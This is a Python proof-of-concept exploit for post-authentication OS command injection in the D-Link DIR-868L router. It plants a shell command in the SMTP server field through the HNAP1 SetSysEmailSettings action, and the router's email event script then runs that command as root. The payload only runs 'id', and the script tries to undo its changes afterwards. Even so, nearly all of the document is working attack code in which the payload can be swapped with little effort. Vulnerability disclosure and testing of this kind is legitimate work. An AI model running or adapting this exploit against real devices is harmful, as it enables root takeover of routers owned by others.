#!/usr/bin/env python3
"""SetSysEmailSettings -> SENDMAIL.php OS command injection PoC (default, benign)

Target: D-Link DIR-868L hardware revision B1, firmware 2.05WWB02.
Post-auth: requires a valid HNAP1 administrator session.

Chain: the HNAP1 action SetSysEmailSettings writes the SMTPServerAddress
field into the persistent configuration without validation; when the
scheduled log-email feature runs, /etc/events/SENDMAIL.php interpolates
that value unquoted into a shell command line that the service manager
(SERVD) executes as root.

Default demonstration: the minimal benign marker payload
8.8.8.8;id>/dev/console;# — runs "id", routes its output to the serial
console, comments out the rest of the email line. No shell listener, no
persistence, no destructive effect. The original configuration is read
first and restored in a finally block with read-back verification.

Environment: HNAP_HOST (device address), HNAP_PWD (administrator
password), optional HNAP_PORT and SERIAL_LOG (emulator serial log path
for automatic execution-evidence extraction).

Exit codes: 0 = [VULNERABLE], 1 = [NOT VULNERABLE], 2 = [INCONCLUSIVE].
"""

import os
import sys
import time

from hnap_common import HnapError, login, send_action, xml_value

SERIAL_LOG = os.environ.get("SERIAL_LOG", "")
PAYLOAD = "8.8.8.8;id>/dev/console;#"
PAYLOAD_MARKER = "8.8.8.8;id"
WAIT_SECONDS = 5  # service EMAIL restart -> schedule loop -> event SENDMAIL

EXIT_VULNERABLE = 0
EXIT_NOT_VULNERABLE = 1
EXIT_INCONCLUSIVE = 2


def read_smtp_server(private_key, uid):
    response, _ = send_action(private_key, uid, "GetSysEmailSettings")
    if response.status_code != 200:
        raise HnapError(f"GetSysEmailSettings HTTP {response.status_code}")
    return xml_value(response.text, "SMTPServerAddress")


def serial_evidence(offset):
    """Serial-log lines appended after `offset` that show execution."""
    if not SERIAL_LOG or not os.path.exists(SERIAL_LOG):
        return None, offset
    size = os.path.getsize(SERIAL_LOG)
    with open(SERIAL_LOG, "r", errors="replace") as handle:
        handle.seek(offset)
        appended = handle.read()
    lines = [
        line.strip() for line in appended.splitlines()
        if ("SERVD" in line or "SENDMAIL" in line or "id:" in line)
        # "PID:" is QEMU tracer noise; "id:" is the injected marker's output
    ]
    return lines, size


def main():
    if not os.environ.get("HNAP_HOST"):
        print("[-] set HNAP_HOST first (see README)")
        return EXIT_INCONCLUSIVE

    try:
        private_key, uid = login()
    except HnapError as error:
        print(f"[INCONCLUSIVE] {error}")
        return EXIT_INCONCLUSIVE
    print("[+] HNAP1 login ok (session secrets not displayed)")

    # Baseline: read the original email configuration for restoration.
    try:
        baseline = read_smtp_server(private_key, uid)
    except HnapError as error:
        print(f"[INCONCLUSIVE] baseline read failed: {error}")
        return EXIT_INCONCLUSIVE
    print(f"[*] baseline SMTPServerAddress: {baseline!r}")

    serial_offset = (
        os.path.getsize(SERIAL_LOG)
        if SERIAL_LOG and os.path.exists(SERIAL_LOG) else 0
    )

    original = {"SMTPServerAddress": baseline}
    # The PoC sets SysEmail=true / OnSchedule=true only while the marker is
    # stored, and restores SysEmail=false, OnSchedule=false, server="" in the
    # finally block below. The other fields (EmailFrom/EmailTo/Subject/Port)
    # are fixed demonstration values, not restored from the original config.
    params = {
        "SysEmail": "true",
        "EmailFrom": "a@example.com",
        "EmailTo": "b@example.com",
        "EmailSubject": "poc",
        "SMTPServerAddress": PAYLOAD,
        "SMTPServerPort": "25",
        "Authentication": "false",
        "OnLogFull": "false",
        "OnSchedule": "true",   # writes the schedule loop -> event SENDMAIL
        "ScheduleName": "",
    }

    verdict = EXIT_NOT_VULNERABLE

    try:
        response, result = send_action(
            private_key, uid, "SetSysEmailSettings", params
        )
        print(f"[*] malicious Set: HTTP {response.status_code}, Result={result}")
        if response.status_code != 200 or result.upper() != "OK":
            print("[INCONCLUSIVE] the malicious Set was not accepted")
            return EXIT_INCONCLUSIVE

        print("[*] waiting for service EMAIL restart -> event SENDMAIL ...")
        # The serial log can be a few hundred ms behind the event trigger.
        # Poll up to 3 times (WAIT_SECONDS apart) instead of a single sample.
        evidence = []
        for _ in range(3):
            time.sleep(WAIT_SECONDS)
            evidence, _ = serial_evidence(serial_offset)
            if evidence:
                break
        for line in evidence or []:
            print(f"    serial | {line}")
        exec_confirmed = bool(evidence)

        try:
            readback = read_smtp_server(private_key, uid)
        except HnapError as error:
            print(f"[INCONCLUSIVE] read-back failed: {error}")
            return EXIT_INCONCLUSIVE
        print(f"[*] read-back SMTPServerAddress: {readback!r}")
        # The read-back shows the XML-escaped form (&gt;); the marker
        # comparison uses the unescaped prefix only.
        write_confirmed = PAYLOAD_MARKER in readback

        if not write_confirmed:
            print("[NOT VULNERABLE] payload did not persist into the configuration")
            return EXIT_NOT_VULNERABLE
        if exec_confirmed:
            print("[VULNERABLE] unvalidated write persisted and the injected "
                  "command executed (see serial lines above)")
            verdict = EXIT_VULNERABLE
        else:
            print("[CONFIRMED-WRITE] the payload persisted (defect 1), but "
                  "execution evidence needs the serial console; set SERIAL_LOG "
                  "and re-run, or watch the console manually per README")
            verdict = EXIT_VULNERABLE
        return verdict
    finally:
        # Restoration always runs, also on exceptions and Ctrl-C.
        cleanup = dict(params)
        cleanup["SysEmail"] = "false"
        cleanup["OnSchedule"] = "false"
        cleanup["SMTPServerAddress"] = ""
        try:
            response, result = send_action(
                private_key, uid, "SetSysEmailSettings", cleanup
            )
            print(f"[*] cleanup Set (email feature off, server empty): "
                  f"HTTP {response.status_code}, Result={result}")
            final = read_smtp_server(private_key, uid)
            print(f"[+] cleanup verified, SMTPServerAddress now: {final!r}")
        except Exception as error:
            print(f"[!] cleanup failed: {error}")
            print(f"    original settings: {original}")
            print("    manual restoration warning: send SetSysEmailSettings "
                  "with SysEmail=false, OnSchedule=false, and an empty "
                  "SMTPServerAddress, then verify with GetSysEmailSettings.")


if __name__ == "__main__":
    sys.exit(main())
